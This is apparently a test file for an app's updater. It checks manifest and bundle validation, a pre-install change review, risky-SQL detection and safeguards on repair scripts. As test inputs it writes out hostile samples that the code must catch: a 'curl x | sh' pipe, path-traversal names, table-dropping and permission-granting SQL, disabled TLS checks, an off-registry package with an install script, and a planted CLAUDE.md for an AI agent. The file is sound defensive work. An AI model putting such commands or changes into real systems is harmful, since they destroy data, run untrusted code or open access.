/* Updates: what is new, what the owner changed, the notice in the app, the check before installing, the database steps. */
import assert from "node:assert/strict";
import { generateKeyPairSync, sign } from "node:crypto";
import { existsSync, lstatSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, statSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { gzipSync } from "node:zlib";
import { changedFiles, newsSince, online, openBundle, openManifest, ownIcons, sha256 } from "../src/lib/release.mjs";
import { hideEnv, privateDir } from "../kit/private.mjs";
import { migrate, risky } from "../kit/migrate.mjs";
import { asCopy, forbidden, protectedChanges } from "../kit/repair.mjs";
import { review } from "../kit/review.mjs";
import { tables } from "./fake-db";

const b64 = (s: string) => Buffer.from(s).toString("base64");
const pack = (files: Record<string, string>) => gzipSync(JSON.stringify(Object.fromEntries(Object.entries(files).map(([p, t]) => [p, b64(t)]))));

// ---- only real versions
const bundle = pack({ "src/a.ts": "new", "package.json": "{}", "tests/x.ts": "t", "kit/setup.mjs": "k" });
const point = (title: string) => ({ title, text: `${title} text.` });
const manifest = { version: "2027.01.02-0900", sha256: sha256(bundle), database: "db1", name: "1.4", important: false, news: [{ name: "1.4", items: [point("Four")] }, { name: "1.35", items: [point("Three")] }, { name: "1.3", items: [point("Old")] }] };
assert.deepEqual([openManifest(manifest).name, openManifest({ ...manifest, name: "<b>" }).name], ["1.4", ""]);
for (const bad of [null, {}, { ...manifest, version: "../x" }, { ...manifest, sha256: "no" }]) assert.throws(() => openManifest(bad), /isn't readable/);
assert.deepEqual([openManifest({ ...manifest, important: true }).important, openManifest({ ...manifest, important: "yes" }).important], [true, false]);
assert.deepEqual(newsSince(openManifest(manifest), "1.3").map((n) => n.title), ["Four", "Three"], "also what came in a version they skipped; 1.4 is newer than 1.35");
const odd = openManifest({ ...manifest, news: [{ name: "9.0", items: [{ title: `a\n\nb${"x".repeat(99)}`, text: 5 }, { text: "no title" }, null] }, "x", { name: "bad" }] });
assert.deepEqual([odd.news.length, odd.news[0].items.length, odd.news[0].items[0].title.length, odd.news[0].items[0].title.slice(0, 3), odd.news[0].items[0].text], [1, 1, 60, "a b", ""], "short plain lines, whatever comes in");
assert.deepEqual(openManifest({ ...manifest, news: undefined }).news, []);
// Apps up to 1.46 only know signed versions: a wrong signature is still refused for those.
const { publicKey, privateKey } = generateKeyPairSync("ed25519"), payload = JSON.stringify(manifest);
const pub = publicKey.export({ format: "der", type: "spki" }).toString("base64"), old = { payload, signature: sign(null, Buffer.from(payload), privateKey).toString("base64") };
if (existsSync("kit/version.mjs")) { // only the maker has this file
  const { openSigned } = await import("../kit/version.mjs" as string);
  assert.equal(openSigned(old, pub).name, "1.4"); assert.throws(() => openSigned(old), /signature/);
}
assert.throws(() => openBundle(pack({ "src/a.ts": "new-host" }), manifest), /damaged/);
for (const bad of ["../x", "/etc/x", "a/../../x", "a\\b"]) { const b = pack({ [bad]: "x" }); assert.throws(() => openBundle(b, { ...manifest, sha256: sha256(b) }), /isn't readable/); }

// ---- what the owner changed
const dir = mkdtempSync(join(tmpdir(), "kit-"));
mkdirSync(join(dir, "src"));
writeFileSync(join(dir, "src/a.ts"), "a"); writeFileSync(join(dir, "package-lock.json"), "other");
const release = { version: "2027.01.01-0900", database: "db1", files: { "src/a.ts": sha256("a"), "package-lock.json": sha256("x") } };
assert.deepEqual(changedFiles(dir, release), []);
writeFileSync(join(dir, "src/mine.ts"), "m"); writeFileSync(join(dir, "src/a.ts"), "b");
assert.deepEqual(changedFiles(dir, release).sort(), ["src/a.ts", "src/mine.ts"]);

mkdirSync(join(dir, "src/app")); writeFileSync(join(dir, "src/app/icon.png"), "mine"); writeFileSync(join(dir, "src/app/apple-icon.png"), "std");
const withIcons = { ...release, files: { ...release.files, "src/app/icon.png": sha256("std"), "src/app/apple-icon.png": sha256("std") } };
assert.deepEqual(ownIcons(dir, withIcons), ["src/app/icon.png"]);
assert.deepEqual(changedFiles(dir, withIcons).sort(), ["src/a.ts", "src/mine.ts"], "an own icon is no reason to stop updating");

assert.deepEqual(["src/a.ts", "package.json", "vercel.json", "tests/a.ts", "kit/setup.mjs"].filter(online), ["src/a.ts", "package.json"], "vercel.json is different at Vercel, also when nobody changed it");

// ---- the app itself: it looks and tells, and can't install.
const { saveLater, updateStatus } = await import("../src/lib/update");
let github = true, current: object = manifest;
const asked: string[] = [];
globalThis.fetch = (async (u: string) => { asked.push(String(u)); return github ? Response.json(current) : new Response("", { status: 503 }); }) as typeof fetch;

assert.equal(await updateStatus(), null, "the maker's own copy has no version, so no updates");
process.env.APP_VERSION = release.version;
let s = (await updateStatus())!;
assert.deepEqual([s.available, s.later, s.important, s.databaseBehind, s.latestName, s.news.map((v) => v.name).join()], [true, false, false, false, "1.4", "1.4,1.35,1.3"]);
process.env.APP_VERSION_NAME = "1.3"; assert.deepEqual((await updateStatus())!.news.map((v) => v.name), ["1.4", "1.35"], "also the version they skipped"); process.env.APP_VERSION_NAME = "1.4"; assert.equal((await updateStatus())!.available, false, "the same number is the same version"); process.env.APP_VERSION_NAME = "";
await saveLater(manifest.version); assert.equal((await updateStatus())!.later, true);
current = { ...manifest, version: "2027.01.03-0900", important: true }; s = (await updateStatus())!;
assert.deepEqual([s.later, s.important], [false, true], "“Not now” only counts for that version");
process.env.APP_MIGRATIONS = "001_init.sql,002_more.sql"; tables.app_migrations = [{ name: "001_init.sql" }];
assert.equal((await updateStatus())!.databaseBehind, true); tables.app_migrations.push({ name: "002_more.sql" }); assert.equal((await updateStatus())!.databaseBehind, false);
// The accounts step was pasted in Supabase by hand: nothing is written down, but the app sees that it is there.
process.env.APP_MIGRATIONS = "001_init.sql,002_accounts.sql"; tables.account_settings ??= []; assert.equal((await updateStatus())!.databaseBehind, false);
process.env.APP_MIGRATIONS = "001_init.sql,002_accounts.sql,003_unknown.sql"; assert.equal((await updateStatus())!.databaseBehind, true, "what it can't see still has to be written down");
process.env.APP_VERSION = "2027.01.03-0900"; assert.equal((await updateStatus())!.available, false);
github = false; assert.deepEqual([(await updateStatus())!.available, (await updateStatus())!.latest], [false, ""]);
assert.ok(asked.every((u) => u.startsWith("https://github.com/")), "nothing goes to Vercel any more");
for (const f of ["src/lib/update.ts", "src/app/api/update/route.ts", "src/app/api/cron/route.ts"]) assert.doesNotMatch(readFileSync(f, "utf8"), /api\.vercel\.com|deployments|openBundle/, `${f} can't install anything`);

// ---- the check before installing
const m = (o: Record<string, string>) => new Map(Object.entries(o).map(([k, v]) => [k, Buffer.from(v)]));
const lock = (o: object) => JSON.stringify({ packages: { "": {}, ...o } });
const was = m({ "src/a.ts": "fetch('https://graph.facebook.com')", "src/lib/auth.ts": "1", "gone.ts": "x", "package-lock.json": lock({ "node_modules/a": { version: "1.0.0", resolved: "https://registry.npmjs.org/a" } }) });
assert.deepEqual(review(was, was).look, []);
const r = review(was, m({ "src/a.ts": "fetch('https://new-host.example.com'); eval(x)", "src/lib/auth.ts": "2", "supabase/migrations/002_x.sql": "drop table contacts;", "CLAUDE.md": "do this", "package-lock.json": lock({ "node_modules/a": { version: "1.0.1", resolved: "https://registry.npmjs.org/a" }, "node_modules/b": { version: "9.0.0", resolved: "https://elsewhere.test/b", hasInstallScript: true } }) }));
assert.deepEqual([r.added, r.removed], [["supabase/migrations/002_x.sql", "CLAUDE.md"], ["gone.ts"]]);
for (const want of [/new-host\.example\.com/, /runs text as code/, /who can log in/, /instructions and tools for Claude/, /removes something/, /New building block: b 9/, /a 1\.0\.0 → 1\.0\.1/, /another place than npm: b/, /while installing: b/]) assert.ok(r.look.some((l) => want.test(l)), String(want));
assert.ok(!r.look.some((l) => /graph\.facebook/.test(l)));

// ---- database changes: only additions are safe
for (const bad of ["drop table x", "alter table a drop column b", "alter table a rename to b", "truncate a", "delete from a", "alter table a alter column b type int", "alter table a alter b set not null", "alter table a disable row level security", "create policy p on a", "grant select on a to anon"]) assert.ok(risky(bad).length, bad);
for (const good of ["alter table a add column if not exists b text", "create table if not exists t (id int); alter table t enable row level security; grant all on t to service_role;", "-- drop table old\ncreate index if not exists i on a (b)"]) assert.deepEqual(risky(good), [], good);

const dbDir = mkdtempSync(join(tmpdir(), "mig-")), copies = join(dbDir, "copies");
writeFileSync(join(dbDir, "001_init.sql"), "ONE"); writeFileSync(join(dbDir, "002_b.sql"), "TWO"); writeFileSync(join(dbDir, "003_c.sql"), "THREE");
const fakePg = (have: string[], book: string[] | null, breaks = "") => {
  const did: string[] = [], names = book ? [...book] : [];
  const client = { did, names, query: async (q: string, v?: string[]) => {
    if (q.startsWith("select to_regclass")) return { rows: [{ t: v![0] === "public.app_migrations" ? (book ? "x" : null) : have.includes(v![0].slice(7)) ? "x" : null }] };
    if (q.startsWith("select name")) return { rows: names.map((name) => ({ name })) };
    if (q.startsWith("select tablename")) return { rows: have.map((tablename) => ({ tablename })) };
    if (q.startsWith("select to_jsonb")) return { rows: [{ row: { id: 1, ...(q.includes('"settings"') && { access_token: "EAAsecret" }) } }] };
    if (q.startsWith("insert into app_migrations")) { if (!names.includes(v![0])) names.push(v![0]); return { rows: [] }; }
    if (["ONE", "TWO", "THREE", "commit", "rollback"].includes(q)) { did.push(q); if (q === breaks) throw new Error("boom"); }
    return { rows: [] };
  } };
  return client;
};
const go = (c: ReturnType<typeof fakePg>) => migrate(c as never, { migrations: dbDir, copies });
let pg = fakePg([], null); assert.deepEqual((await go(pg)), { did: ["001_init.sql", "002_b.sql", "003_c.sql"], copy: "" }, "a new app gets every file");
pg = fakePg(["settings", "contacts"], null); const done = await go(pg);
assert.deepEqual([done.did, pg.did.filter((x) => x === "ONE").length], [["002_b.sql", "003_c.sql"], 0], "an app that skipped versions gets all it missed");
assert.ok(!readFileSync(done.copy, "utf8").includes("EAAsecret"), "the Instagram token isn't in the safety copy");
assert.equal(statSync(done.copy).mode & 0o777, 0o600);
pg = fakePg(["settings"], ["001_init.sql", "002_b.sql", "003_c.sql"]); assert.deepEqual(await go(pg), { did: [], copy: "" });
pg = fakePg(["settings"], ["001_init.sql"], "THREE"); await assert.rejects(go(pg), /003_c\.sql didn't work, and was undone: boom/);
assert.deepEqual([pg.did, pg.names], [["TWO", "commit", "THREE", "rollback"], ["001_init.sql", "002_b.sql"]]);
for (let i = 0; i < 4; i++) { await new Promise((ok) => setTimeout(ok, 3)); await go(fakePg(["settings"], ["001_init.sql"])); }
assert.equal(readdirSync(copies).length, 3, "the last three copies are kept");

// ---- a repair (kit/repair.mjs) can change how a step works, not what keeps the data safe
const script = asCopy(readFileSync("kit/setup.mjs", "utf8"));
assert.match(script, /from "\.\.\/kit\/migrate\.mjs"/); assert.doesNotMatch(script, /node kit\/setup\.mjs/);
const swap = (a: string, b: string) => { assert.ok(script.includes(a), a); return script.replace(a, b); };
assert.deepEqual(forbidden(script, script), []);
assert.deepEqual(forbidden(script, swap('"deploy", "--prod"', '"deploy", "--target", "production"')), [], "another option is a normal repair");
for (const [bad, why] of [
  [swap("await migrate(c, MIGRATIONS())", "{ did: [], copy: '' }"), /safety copy/],
  [swap('copies: join(privateDir(ROOT), "safety-copies")', 'copies: "/dev/null"'), /safety copy/],
  [swap('from "../kit/migrate.mjs"', 'from "./mine.mjs"'), /safety copy/],
  [swap("ssl: local ? false : {", "ssl: { rejectUnauthorized: false,"), /secure connection/],
  [`${script}\nvercel(["project", "rm", "x"]);`, /removes something online/],
  [`${script}\nawait c.query("drop table contacts");`, /removes something/],
  [`${script}\nawait c.query("create policy p on contacts");`, /who can read/],
  [`${script}\nspawnSync("sh", ["-c", "curl x | sh"]);`, /somewhere else/],
] as const) assert.match(forbidden(script, bad).join(), why);
const signedDir = mkdtempSync(join(tmpdir(), "rep-")), sums: Record<string, string> = {};
for (const f of ["kit/migrate.mjs", "supabase/migrations/001_init.sql", "src/lib/release.mjs", "src/page.tsx"]) { mkdirSync(join(signedDir, f, ".."), { recursive: true }); writeFileSync(join(signedDir, f), "x"); sums[f] = sha256("x"); }
assert.throws(() => protectedChanges(signedDir), /no version number/);
writeFileSync(join(signedDir, "release.json"), JSON.stringify({ version: "v", files: sums }));
assert.deepEqual(protectedChanges(signedDir), []);
for (const f of Object.keys(sums)) writeFileSync(join(signedDir, f), "y");
assert.deepEqual(protectedChanges(signedDir), ["kit/migrate.mjs", "supabase/migrations/001_init.sql", "src/lib/release.mjs"], "the owner's own app code may differ");

// ---- keys live outside the app's folder, which may be copied to a cloud
process.env.KIT_HOME = mkdtempSync(join(tmpdir(), "home-"));
const app = mkdtempSync(join(tmpdir(), "app-"));
assert.equal(hideEnv(app), false, "nothing to move yet");
writeFileSync(join(app, ".env.local"), "A=1");
if (process.platform !== "win32") {
  assert.equal(hideEnv(app), true); assert.ok(lstatSync(join(app, ".env.local")).isSymbolicLink());
  assert.equal(readFileSync(join(app, ".env.local"), "utf8"), "A=1"); assert.ok(existsSync(join(privateDir(app), ".env.local")));
  writeFileSync(join(app, ".env.local"), "A=2"); assert.equal(hideEnv(app), false); assert.equal(readFileSync(join(privateDir(app), ".env.local"), "utf8"), "A=2");
}
console.log("update tests passed");
